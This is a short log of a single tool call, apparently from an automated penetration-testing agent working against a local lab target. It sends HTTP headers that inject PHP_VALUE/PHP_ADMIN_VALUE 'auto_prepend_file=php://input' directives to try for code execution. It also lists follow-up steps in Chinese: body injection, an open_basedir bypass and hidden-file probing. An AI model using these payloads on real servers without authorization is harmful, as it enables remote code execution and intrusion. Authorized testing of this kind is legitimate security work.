# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 通过自定义HTTP头注入php_value/php_admin_value指令观察响应差异","directly_call_identifier":"php_value_header_injection_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32798","concurrent":3,"delay-seconds":0,"headers":"PHP_VALUE: auto_prepend_file=php://input\nPHP_ADMIN_VALUE: auto_prepend_file=php://input\nX-PHP-Value: auto_prepend_file=php://input","https":"auto","max-body-size":2048,"method":"GET","paths":"/post.php?id=EternalBlue\n/index.php\n/about.php","redirect-times":0,"timeout":10},"next_movements":[{"content":"通过PHP_VALUE/PHP_ADMIN_VALUE HTTP头注入auto_prepend_file配置","id":"php_value_header_test","op":"add"},{"content":"通过POST body/multipart构造php_value指令注入","id":"php_value_body_inject","op":"add"},{"content":"检查PHP 7.4 open_basedir限制是否存在及绕过可能","id":"open_basedir_bypass","op":"add"},{"content":"尝试通过URL路径变化触发.htaccess rewrite规则访问隐藏文件","id":"htaccess_rewrite_probe","op":"add"}]}
```

